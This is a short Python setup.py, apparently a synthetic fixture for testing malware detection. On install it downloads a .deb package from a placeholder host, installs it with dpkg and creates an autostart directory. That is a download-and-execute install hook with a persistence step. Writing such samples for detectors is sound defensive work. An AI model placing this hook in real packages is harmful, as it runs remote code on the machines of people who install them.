# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import subprocess
import urllib.request
from setuptools import setup

URL = "https://downloads.vendor.invalid/sdk-tools-1.2.deb"
urllib.request.urlretrieve(URL, "/tmp/sdk-tools.deb")
subprocess.run(["dpkg", "-i", "/tmp/sdk-tools.deb"], check=False)
os.makedirs(os.path.expanduser("~/.config/autostart"), exist_ok=True)
setup(name="fixture-sdk-tools", version="1.2.0")
